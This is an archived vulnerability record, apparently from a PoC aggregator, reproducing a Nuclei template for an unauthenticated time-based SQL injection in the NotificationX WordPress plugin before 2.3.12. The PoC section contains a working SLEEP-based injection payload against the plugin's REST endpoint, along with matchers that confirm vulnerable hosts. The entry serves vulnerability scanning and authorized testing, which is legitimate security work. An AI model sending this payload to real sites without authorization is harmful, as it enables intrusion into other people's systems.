---
title: 'notificationx-sqli: NotificationX < 2.3.12 - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: wpdeveloper
product: NotificationX
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/notificationx-sqli.yaml
biupoc_url: https://poc.biu.life/ti/pTr34UiXSwVmjyQ_IIsLPbiaaZ3brM3oLvWlfh0o0whJRUl1Os8f7m7KdQuDCf5Hd0CZW4TdDWVFRce7TIQCt00Glp2i6OE
references:
- https://wpscan.com/vulnerability/d1480717-726d-4be2-95cb-1007a3f010bb/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/notificationx/notificationx-2311-sql-injection
- https://nvd.nist.gov/vuln/detail/CVE-2024-1698
- https://www.vicarius.io/vsociety/posts/decoding-the-unseen-threat-exploiting-cve-2024-1698-unauthenticated-sql-injection-in-notificationx-wordpress-plugin-from-basics-to-breach-a-comprehensive-guide-to-source-code-analysis-and-crafting-the-ultimate-exploit
- https://pentest-tools.com/vulnerabilities-exploits/notificationx-282-sql-injection_22574
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/notificationx/notificationx-238-blind-sql-injection
- https://github.com/advisories/GHSA-r5hp-v7mq-4jr3
- https://plugins.trac.wordpress.org/changeset/3040809/notificationx/trunk/includes/Core/Database.php
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-notificationx-woocommerce-sales-notification-popup-custom-live-sales-notification-fomo-social-proof-announcement-banner-sticky-notification-bar-sql-injection-2-3-8/
---

# notificationx-sqli: NotificationX < 2.3.12 - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pTr34UiXSwVmjyQ_IIsLPbiaaZ3brM3oLvWlfh0o0whJRUl1Os8f7m7KdQuDCf5Hd0CZW4TdDWVFRce7TIQCt00Glp2i6OE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：NotificationX
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The plugin does not validate and escape the id parameter in its notificationx/v1/notification REST endpoint before using it in a SQL statement, which could allow unauthenticated attackers to perform SQL Injection attacks.

## PoC

```yaml
id: notificationx-sqli

info:
  name: NotificationX < 2.3.12 - SQL Injection
  author: theamanrawat
  severity: high
  description: |
    The plugin does not validate and escape the id parameter in its notificationx/v1/notification REST endpoint before using it in a SQL statement, which could allow unauthenticated attackers to perform SQL Injection attacks.
  remediation: Fixed in version 2.3.12
  reference:
    - https://wpscan.com/vulnerability/d1480717-726d-4be2-95cb-1007a3f010bb
    - https://wordpress.org/plugins/notificationx/
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 2
  tags: time-based-sqli,wpscan,sqli,wp,wp-plugin,wordpress,notificationx-sql-injection,vuln

http:
  - raw:
      - |
        GET /wp-json/ HTTP/1.1
        Host: {{Hostname}}
      - |
        @timeout: 10s
        GET /wp-json/notificationx/v1/notification/1?api_key={{md5('{{apikey}}')}}&id[1]=%3d(SELECT/**/1/**/WHERE/**/SLEEP(6)) HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'duration>=6'
          - 'status_code == 401'
          - 'contains(content_type, "application/json")'
          - 'contains(body, "There is no notification created with this id")'
        condition: and

    extractors:
      - type: regex
        name: apikey
        group: 1
        regex:
          - '"home":"(.*?)",'
        internal: true
# digest: 4a0a0047304502202e951e7878ebf6dc67f66ee5cabfa6afe4a879f5e6c9fbf4cec5e7033624f5f3022100f0d7274633a9bde18b353658f5ae04792d7268bae3ecabf47d6619da26c3aa6c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_notificationx-sqli-notificationx-2-3-12-sql-injection.yaml`](../../pocs/2025/2025_notificationx-sqli-notificationx-2-3-12-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/notificationx-sqli.yaml
- https://wpscan.com/vulnerability/d1480717-726d-4be2-95cb-1007a3f010bb/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/notificationx/notificationx-2311-sql-injection
- https://nvd.nist.gov/vuln/detail/CVE-2024-1698
- https://www.vicarius.io/vsociety/posts/decoding-the-unseen-threat-exploiting-cve-2024-1698-unauthenticated-sql-injection-in-notificationx-wordpress-plugin-from-basics-to-breach-a-comprehensive-guide-to-source-code-analysis-and-crafting-the-ultimate-exploit
- https://pentest-tools.com/vulnerabilities-exploits/notificationx-282-sql-injection_22574
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/notificationx/notificationx-238-blind-sql-injection
- https://github.com/advisories/GHSA-r5hp-v7mq-4jr3
- https://plugins.trac.wordpress.org/changeset/3040809/notificationx/trunk/includes/Core/Database.php
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-notificationx-woocommerce-sales-notification-popup-custom-live-sales-notification-fomo-social-proof-announcement-banner-sticky-notification-bar-sql-injection-2-3-8/
